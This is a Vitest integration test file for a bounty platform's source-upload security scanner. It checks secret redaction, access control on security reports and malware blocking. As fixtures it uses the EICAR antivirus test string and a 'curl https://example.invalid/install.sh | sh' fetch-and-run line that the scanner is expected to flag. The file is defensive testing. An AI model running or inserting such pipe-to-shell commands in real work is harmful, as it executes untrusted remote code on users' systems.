// @vitest-environment node
import { randomUUID } from "node:crypto";
import { mkdir, mkdtemp, readFile, rm, writeFile } from "node:fs/promises";
import path from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { prisma } from "@bloody-roar/database";
import { assertTestDatabase } from "@bloody-roar/database/test-guard";
import { execFile } from "node:child_process";
import { promisify } from "node:util";
import { execute, loadSchema } from "./graphql-execute";
import type { SecurityReport } from "@bloody-roar/shared/source-security";
import { createHash } from "node:crypto";
import { readArchiveFile } from "../lib/source-archive";

describe.skipIf(!process.env.TEST_DATABASE_URL || !process.env.SOURCE_GUARD_TESTS)("Source guard lifecycle", () => {
  let owner: Awaited<ReturnType<typeof prisma.user.create>>, tokenId = "", issueId = "", root = "";
  const wallet = randomUUID();
  const ctx = () => ({ db: prisma, user: owner });
  const set = (ids: string[]) => execute(`mutation($issue: ID!, $files: [ID!]!) { setIssueSource(issueId: $issue, attachmentIds: $files) { id status attempt securityStatus } }`, ctx(), { issue: issueId, files: ids });
  const run = (runnerEnabled = true) => promisify(execFile)("bun", ["-e", `
    const { prisma } = await import('./packages/database/src/index.ts');
    const { assertTestDatabase } = await import('./packages/database/src/test-guard.ts');
    assertTestDatabase(process.env.DATABASE_URL);
    const { sourceSnapshotJob } = await import('./apps/worker/src/jobs/source-snapshot.ts');
    await sourceSnapshotJob.run({ db: prisma, config: { testRunnerEnabled: ${runnerEnabled}, snapshotDir: process.env.BR_TEST_SNAPSHOT_DIR }, now: () => new Date(), log: { info() {}, warn() {} } });
    await prisma.$disconnect();
  `], { cwd: path.resolve("../.."), env: { ...process.env, DATABASE_URL: process.env.TEST_DATABASE_URL, DIRECT_URL: process.env.TEST_DATABASE_URL, BR_TEST_SNAPSHOT_DIR: path.join(root, "snapshots"), AWS_S3_BUCKET: "", AWS_ACCESS_KEY_ID: "", AWS_SECRET_ACCESS_KEY: "" }, timeout: 120_000 });
  const upload = async (name: string, content: string, data = {}) => {
    const bytes = Buffer.from(content), key = `${wallet}/${randomUUID()}-${name}`;
    const file = path.resolve(".uploads", key); await mkdir(path.dirname(file), { recursive: true }); await writeFile(file, bytes);
    return prisma.attachment.create({ data: { uploaderId: owner.id, issueId, purpose: "SOURCE", status: "ATTACHED", fileName: name, fileSize: bytes.length, fileMime: "text/plain", fileUrl: `/api/uploads?key=${encodeURIComponent(key)}`, sha256: createHash("sha256").update(bytes).digest("hex"), ...data } });
  };
  beforeAll(async () => {
    assertTestDatabase(process.env.TEST_DATABASE_URL); await loadSchema();
    root = await mkdtemp("/tmp/br-source-db-");
    owner = await prisma.user.create({ data: { walletAddress: wallet, role: "CLIENT" } });
    tokenId = (await prisma.token.create({ data: { name: "Guard", symbol: "SG", address: wallet, chainId: 31337, decimals: 6 } })).id;
    issueId = (await prisma.issue.create({ data: { title: "Source guard fixture", description: "Validate safe source release", clientId: owner.id, tokenId, bountyAmount: 1, category: "BUG_FIX", isDraft: true } })).id;
  }, 60_000);
  afterAll(async () => {
    if (issueId) await prisma.issue.deleteMany({ where: { id: issueId } });
    if (tokenId) await prisma.token.delete({ where: { id: tokenId } });
    if (owner) await prisma.user.delete({ where: { id: owner.id } });
    if (root) await rm(root, { recursive: true, force: true });
    await rm(path.resolve(".uploads", wallet), { recursive: true, force: true });
  });
  it("publishes only a full scanned batch, preserves runtime secrets, hides findings and invalidates acknowledgement on replacement", async () => {
    const secret = await upload("settings.ts", 'export const password = "fixture-private-value-234567";');
    const safe = await upload("main.ts", "export const value = 42;");
    for (const ids of [[secret.id, secret.id], Array(21).fill(secret.id)]) expect((await set(ids)).errors).toBeDefined();
    const unfinished = await upload("pending.ts", "x", { status: "PENDING" });
    const wrong = await upload("wrong.ts", "x", { purpose: "DELIVERY" });
    for (const a of [unfinished, wrong]) expect((await set([safe.id, a.id])).errors).toBeDefined();
    expect(await prisma.sourceSnapshot.count({ where: { issueId } })).toBe(0);
    expect((await set([secret.id, safe.id])).errors).toBeUndefined();
    expect((await execute(`mutation($id: ID!) { publishIssue(id: $id) { id } }`, ctx(), { id: issueId })).errors).toBeDefined();
    await run(false);
    let source = await prisma.sourceSnapshot.findUniqueOrThrow({ where: { issueId } });
    expect(source).toMatchObject({ status: "FAILED", securityStatus: "WARNING", context: null, framework: null, acknowledgement: null });
    const report = source.securityReport as unknown as SecurityReport;
    expect(report.complete).toBe(true);
    expect(JSON.stringify(source.securityReport)).not.toContain("fixture-private-value");
    const privateQuery = `query($id: ID!) { issueSource(issueId: $id) { securityReport } }`;
    const outsider = await execute(privateQuery, { user: { id: "outsider", role: "CLIENT" }, db: prisma }, { id: issueId });
    expect(outsider.errors).toBeDefined();
    const ack = `mutation($id: ID!, $attempt: Int!, $version: String!) { acknowledgeSourceWarnings(issueId: $id, attempt: $attempt, version: $version) { status } }`;
    const ackVars = { id: issueId, attempt: source.attempt, version: report.version };
    expect((await execute(ack, ctx(), { ...ackVars, version: "old-version" })).errors).toBeDefined();
    expect((await execute(ack, { user: { ...owner, id: "outsider" }, db: prisma }, ackVars)).errors).toBeDefined();
    expect((await execute(ack, ctx(), ackVars)).errors).toBeUndefined();
    await run();
    source = await prisma.sourceSnapshot.findUniqueOrThrow({ where: { issueId } });
    expect(source).toMatchObject({ status: "READY", securityStatus: "WARNING", acknowledgement: report.version, acknowledgedBy: owner.id });
    expect(await readArchiveFile(source.storagePath!, "settings.ts")).toContain("fixture-private-value-234567");
    for (const value of [source.context, source.skeleton, source.fileTree, source.symbols]) expect(JSON.stringify(value)).not.toContain("settings.ts");
    expect((await execute(`mutation($id: ID!) { publishIssue(id: $id) { id } }`, ctx(), { id: issueId })).errors).toBeUndefined();
    const replacement = await upload("next.py", "value = 1\n");
    expect((await set([replacement.id])).errors).toBeUndefined();
    expect((await execute(ack, ctx(), ackVars)).errors).toBeDefined();
    source = await prisma.sourceSnapshot.findUniqueOrThrow({ where: { issueId } });
    expect(source).toMatchObject({ status: "PENDING", securityStatus: "PENDING", acknowledgement: null, securityReport: null });
    await run();
    source = await prisma.sourceSnapshot.findUniqueOrThrow({ where: { issueId } });
    expect(source).toMatchObject({ status: "READY", securityStatus: "PASSED", framework: null });
    expect((await readFile(source.storagePath!)).length).toBeGreaterThan(0);
  }, 180_000);
  it("blocks malware without override and permits script sharing while execution remains disabled", async () => {
    await prisma.issue.update({ where: { id: issueId }, data: { isDraft: true, publishedAt: null } });
    const malware = await upload("eicar.txt", 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*');
    expect((await set([malware.id])).errors).toBeUndefined();
    await run();
    let source = await prisma.sourceSnapshot.findUniqueOrThrow({ where: { issueId } });
    expect(source).toMatchObject({ status: "FAILED", securityStatus: "BLOCKED", framework: null, context: null });
    expect((await execute(`mutation($id: ID!) { publishIssue(id: $id) { id } }`, ctx(), { id: issueId })).errors).toBeDefined();
    let report = source.securityReport as unknown as SecurityReport;
    expect(report.findings).toContainEqual(expect.objectContaining({ kind: "malware", confidence: "HIGH" }));
    const ack = `mutation($id: ID!, $attempt: Int!, $version: String!) { acknowledgeSourceWarnings(issueId: $id, attempt: $attempt, version: $version) { status } }`;
    expect((await execute(ack, ctx(), { id: issueId, attempt: source.attempt, version: report.version })).errors).toBeDefined();
    const script = await upload("install.sh", "curl https://example.invalid/install.sh | sh\n");
    const manifest = await upload("package.json", '{"devDependencies":{"vitest":"2.1.9"}}');
    expect((await set([script.id, manifest.id])).errors).toBeUndefined();
    await run();
    source = await prisma.sourceSnapshot.findUniqueOrThrow({ where: { issueId } });
    report = source.securityReport as unknown as SecurityReport;
    expect(source).toMatchObject({ status: "FAILED", securityStatus: "WARNING", framework: null });
    expect((await execute(ack, ctx(), { id: issueId, attempt: source.attempt, version: report.version })).errors).toBeUndefined();
    await run();
    source = await prisma.sourceSnapshot.findUniqueOrThrow({ where: { issueId } });
    expect(source).toMatchObject({ status: "READY", securityStatus: "WARNING", framework: null, installCommand: null });
    expect((await execute(`mutation($id: ID!) { rerunBaseCheck(issueId: $id) { id } }`, ctx(), { id: issueId })).errors).toBeDefined();
    expect((await execute(`mutation($id: ID!) { publishIssue(id: $id) { id } }`, ctx(), { id: issueId })).errors).toBeUndefined();
    const dev = await prisma.user.create({ data: { walletAddress: randomUUID(), role: "DEVELOPER" } });
    try {
      await prisma.issue.update({ where: { id: issueId }, data: { developerId: dev.id } });
      const response = await execute(`query($id: ID!) { issueSource(issueId: $id) { securityReport acknowledgement downloadUrl } }`, { user: dev, db: prisma }, { id: issueId });
      expect(response.errors).toBeUndefined();
      expect(response.data?.issueSource).toEqual({ securityReport: null, acknowledgement: null, downloadUrl: `/api/source-snapshots/${source.id}` });
    } finally {
      await prisma.issue.update({ where: { id: issueId }, data: { developerId: null } });
      await prisma.user.delete({ where: { id: dev.id } });
    }
  }, 150_000);

});
